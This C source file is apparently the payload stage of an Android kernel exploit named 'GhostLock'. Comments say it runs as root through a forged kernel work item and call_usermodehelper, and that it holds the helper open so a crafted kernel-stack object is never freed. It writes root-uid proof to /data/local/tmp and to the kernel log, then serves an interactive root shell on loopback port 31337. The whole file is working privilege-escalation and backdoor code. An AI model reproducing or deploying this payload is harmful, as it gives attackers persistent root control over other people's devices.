// Executed by a kworker through the forged work_struct -> call_usermodehelper.
// Stays alive so call_usermodehelper_exec_work (UMH_WAIT_PROC) blocks in
// kernel_wait4 and never reaches kfree() on the crafted kernel-stack object.
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

static void proof(void)
{
    int fd = open("/data/local/tmp/wq_root_proof", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0) {
        char b[256];
        int n = snprintf(b, sizeof(b), "uid=%d euid=%d gid=%d egid=%d pid=%d\n",
                         getuid(), geteuid(), getgid(), getegid(), getpid());
        (void)write(fd, b, (size_t)n);
        fchmod(fd, 0666);
        fsync(fd);  // dirty page cache is lost if the watchdog panics later
        close(fd);
        int dfd = open("/data/local/tmp", O_RDONLY | O_DIRECTORY);
        if (dfd >= 0) { fsync(dfd); close(dfd); }
    }
    // Visible directly in the root shell too.
    int d = open("/dev/kmsg", O_WRONLY);
    if (d >= 0) {
        (void)write(d, "GhostLock: usermodehelper ran as uid=0\n", 38);
        close(d);
    }
}

static int shell_listen(void)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(31337);
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) || listen(s, 4)) return -1;
    return s;
}

static void shell_server(int s)
{
    for (;;) {
        int c = accept(s, 0, 0);
        if (c < 0) continue;
        pid_t p = fork();
        if (p == 0) {
            dup2(c, 0); dup2(c, 1); dup2(c, 2);
            if (c > 2) close(c);
            execl("/system/bin/sh", "sh", "-i", (char *)0);
            _exit(127);
        }
        close(c);
    }
}

int main(void)
{
    close(0); close(1); close(2);
    int n = open("/dev/null", O_RDWR);
    if (n >= 0) { dup2(n, 0); dup2(n, 1); dup2(n, 2); if (n > 2) close(n); }
    signal(SIGPIPE, SIG_IGN);
    // Bind the loopback shell FIRST and touch no filesystem in the parent:
    // the root interface must not depend on the F2FS path that is under load.
    int s = shell_listen();
    // Optional on-disk proof is written by a child; if F2FS is slow, the
    // parent still accepts root shell connections on 127.0.0.1:31337.
    pid_t p = fork();
    if (p == 0) { usleep(200000); proof(); _exit(0); }
    if (s >= 0) shell_server(s);
    for (;;) pause();
    return 0;
}
